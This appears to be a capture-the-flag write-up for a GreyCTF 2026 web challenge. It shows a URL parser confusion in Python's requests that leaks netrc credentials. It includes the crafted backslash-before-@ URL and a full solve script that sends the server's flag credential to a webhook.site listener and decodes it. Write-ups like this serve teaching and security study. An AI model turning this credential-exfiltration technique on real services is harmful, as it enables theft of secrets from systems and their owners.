# GreyCTF 2026 Feedback Form — Web (324 pts)

**Flag:** `grey{please_tell_the_truth_in_the_actual_feedback_form}`

## Challenge

**Remote:** `http://challs.nusgreyhats.org:33467`

> We'd love to hear your thoughts on the competition so far! Anything you have in mind!

A simple feedback form that accepts free-text input, scans it for links, and dispatches `requests.get()` to each link it finds — the classic "link checker" pattern. A `.netrc` file on the server holds the real flag as a credential.

## Recon

**Handout contents:**

```
dist-greyctf_2026_feedback_form/
├── Dockerfile
├── compose.yml
├── server.py
├── .netrc
└── templates/
    └── index.html
```

**`Dockerfile` (key lines):**

```dockerfile
FROM python:3.12-slim
ENV NETRC=/app/.netrc
RUN pip install --no-cache-dir flask requests==2.34.2
COPY server.py .netrc title.png ./
```

Two observations immediately stand out:

1. `NETRC=/app/.netrc` — the `requests` library reads this environment variable to locate a netrc credentials file.
2. `requests==2.34.2` — a specific pinned version; worth investigating parser behaviour at that version.

**`.netrc` (placeholder — real flag is server-side):**

```
machine feedback.nusgreyhats.org login flag password grey{xoxo}
```

The real server's `.netrc` replaces `grey{xoxo}` with the live flag. Any `requests.get()` call whose host resolves to `feedback.nusgreyhats.org` will automatically have `Authorization: Basic base64(flag:<real_flag>)` appended.

**`server.py` (abbreviated):**

```python
LINK_RE = re.compile(r"https?://[^\s<>'\"]+")
MAX_LINKS = 3

@app.post("/api/feedback")
def feedback():
    text = request.form.get("feedback", "")
    for link in LINK_RE.findall(text)[:MAX_LINKS]:
        try:
            response = requests.get(
                link.rstrip(".,;)]}"),
                headers={"User-Agent": "link checker"},
                timeout=3,
            )
            ...
        except requests.RequestException:
            pass
    ...
```

The server calls `requests.get(attacker_controlled_url)` with no auth override, which means `.netrc` auto-auth is fully in play. The question is: can we craft a URL where `requests` thinks the host is `feedback.nusgreyhats.org` (and thus attaches the flag credential), but the actual HTTP connection goes to our listener?

## Vulnerability / key insight

**Class:** URL parser differential between `urllib.parse` (Python stdlib) and `urllib3` — used together inside `requests`.

### How `requests` resolves netrc credentials

In `requests 2.34.2`, the netrc lookup happens in `requests.utils.get_netrc_auth()`:

```python
# simplified from requests/utils.py
from urllib.parse import urlparse
...
netrc_host = urlparse(url).hostname
```

The `hostname` attribute of Python's stdlib `urlparse` result strips userinfo (everything before `@`) and returns only the host component. This lookup happens **before** the URL is passed to `urllib3` for the actual TCP connection.

### How `urllib3` parses the same URL

`urllib3` uses its own URL parser (`urllib3.util.url.parse_url`), which handles the `\@` sequence differently from stdlib's `urlparse`.

For the URL `https://attacker.example\@feedback.nusgreyhats.org/path`:

| Parser | Sees as userinfo | Sees as host | Sends connection to |
|---|---|---|---|
| `urllib.parse.urlparse(...).hostname` | `attacker.example` (stripped) | `feedback.nusgreyhats.org` | — |
| `urllib3` | *(none)* | `attacker.example` | `attacker.example` |

The backslash `\` before `@` is the differentiator. Stdlib interprets `attacker.example\@target.com` as userinfo `attacker.example\` with host `target.com`. urllib3 treats the literal backslash as an opaque path character, seeing `attacker.example` as the host.

### The race condition in the auth pipeline

```
requests.get(url)
  └─ get_netrc_auth(url)                    ← stdlib urlparse → host = feedback.nusgreyhats.org
       └─ attaches Authorization: Basic ...  ← flag credential added here
  └─ PreparedRequest.prepare_url(url)
       └─ urllib3.util.url.parse_url(url)   ← host = attacker.webhook.site
            └─ TCP connect → attacker's server  ← flag credential leaked here
```

The credential is chosen by one parser, but the packet is routed by another. This is a **parser-differential SSRF credential leak** — a subclass of URL confusion attacks.

### General technique

Whenever a library performs two separate URL-parse passes in sequence — one for "what does this URL authorize/authenticate?" and another for "where do I send this?" — a carefully crafted URL that the two parsers disagree on can split authorization from routing. The backslash-before-@ trick exploits a long-standing inconsistency in how different URL parsers handle percent-encoded or unusual delimiter sequences. The same family of attacks has appeared in proxy bypass, OAuth redirect validation, and SSRF filters.

## Exploitation

### Step 1 — Identify the listener

Use [webhook.site](https://webhook.site) to receive the inbound HTTP request. It provides a unique subdomain token per session.

Create a token via the API:
```
POST https://webhook.site/token
→ { "uuid": "<token>" }
```

The listener URL is `https://<token>.webhook.site`.

### Step 2 — Craft the confusion URL

```
https://<token>.webhook.site\@feedback.nusgreyhats.org/<nonce>
```

- stdlib `urlparse(...).hostname` → `feedback.nusgreyhats.org` → netrc attaches `Authorization: Basic base64(flag:<real_flag>)`
- urllib3 → connects to `<token>.webhook.site`, path `\@feedback.nusgreyhats.org/<nonce>`

The `<nonce>` is a random value embedded in the path so we can match this specific callback among all incoming webhook requests.

### Step 3 — Trigger the link checker

```
POST http://challs.nusgreyhats.org:33467/api/feedback
Content-Type: application/x-www-form-urlencoded

feedback=https%3A%2F%2F<token>.webhook.site%5C%40feedback.nusgreyhats.org%2F<nonce>
```

The server's `LINK_RE` regex finds the URL, strips trailing punctuation, and calls `requests.get(url)`.

### Step 4 — Poll the webhook and decode

The webhook.site API returns logged requests:
```
GET https://webhook.site/token/<token>/requests?sorting=newest
```

Find the entry whose `url` contains the nonce, extract the `authorization` header, base64-decode it:

```
Authorization: Basic ZmxhZzpncmV5e3BsZWFzZV90ZWxsX3RoZV90cnV0aF9pbl90aGVfYWN0dWFsX2ZlZWRiYWNrX2Zvcm19
→ decoded: flag:grey{please_tell_the_truth_in_the_actual_feedback_form}
```

### Final solve script

```python
#!/usr/bin/env python3
# writeup/submission/solve/solve.py
import base64
import json
import os
import re
import secrets
import sys
import time
import urllib.error
import urllib.parse
import urllib.request


REMOTE = os.environ.get(
    "FEEDBACK_REMOTE",
    "http://challs.nusgreyhats.org:33467/api/feedback",
)
WEBHOOK = "https://webhook.site"
FLAG_RE = re.compile(r"grey\{[^}]+\}")


def request(method, url, data=None, headers=None, timeout=10):
    body = None if data is None else data.encode()
    req = urllib.request.Request(url, data=body, headers=headers or {}, method=method)
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        return resp.read().decode("utf-8", "replace")


def make_token():
    data = json.loads(request("POST", f"{WEBHOOK}/token"))
    return data["uuid"]


def trigger(token, nonce):
    host = f"{token}.webhook.site"
    payload_url = f"https://{host}\\@feedback.nusgreyhats.org/{nonce}"
    form = urllib.parse.urlencode({"feedback": payload_url})
    headers = {"Content-Type": "application/x-www-form-urlencoded"}
    try:
        request("POST", REMOTE, form, headers=headers, timeout=12)
    except urllib.error.HTTPError as exc:
        exc.read()
    return payload_url


def poll(token, nonce, deadline):
    api = f"{WEBHOOK}/token/{token}/requests?sorting=newest"
    while time.time() < deadline:
        data = json.loads(request("GET", api, timeout=10))
        for item in data.get("data", []):
            if nonce not in item.get("url", ""):
                continue
            headers = {k.lower(): v for k, v in item.get("headers", {}).items()}
            auth_values = headers.get("authorization") or []
            for auth in auth_values:
                if not auth.startswith("Basic "):
                    continue
                decoded = base64.b64decode(auth.split(None, 1)[1]).decode(
                    "utf-8", "replace"
                )
                match = FLAG_RE.search(decoded)
                if match:
                    return match.group(0), decoded, item
        time.sleep(1)
    raise TimeoutError("no matching webhook callback with Basic auth")


def main():
    nonce = os.environ.get("SOLVE_NONCE") or f"codex-{int(time.time())}-{secrets.token_hex(4)}"
    token = make_token()
    payload_url = trigger(token, nonce)
    flag, decoded, item = poll(token, nonce, time.time() + 25)
    print(f"nonce={nonce}")
    print(f"payload={payload_url}")
    print(f"callback_url={item.get('url')}")
    print(f"decoded_auth={decoded}")
    print(flag)
    return 0


if __name__ == "__main__":
    try:
        raise SystemExit(main())
    except Exception as exc:
        print(f"ERROR: {type(exc).__name__}: {exc}", file=sys.stderr)
        raise SystemExit(1)
```

Run: `python3 solve.py` (no dependencies beyond the stdlib + an internet connection to reach webhook.site and the challenge endpoint).

## Flag + lesson

`grey{please_tell_the_truth_in_the_actual_feedback_form}`

**Why it worked:** `requests 2.34.2` applies netrc credential lookup using Python stdlib's `urlparse`, which interprets `user\@host` as userinfo + host. urllib3 — which actually opens the socket — parses the same string as host = `user` with a literal backslash in the path. Because credential selection and request routing use different parsers on the same URL, a single crafted URL can make the library attach credentials for a legitimate host while sending the HTTP packet to an attacker-controlled server.

**Reusable lesson:** Whenever a library makes two independent URL-parse calls — one for security decisions (auth, SSRF filters, allowlists) and one for routing — look for inputs where the two parsers disagree. Backslash-before-@ is a reliable differentiator between stdlib `urlparse` and urllib3. Pinned old versions of `requests` are especially worth checking because the netrc-before-prepare ordering was fixed in later releases.
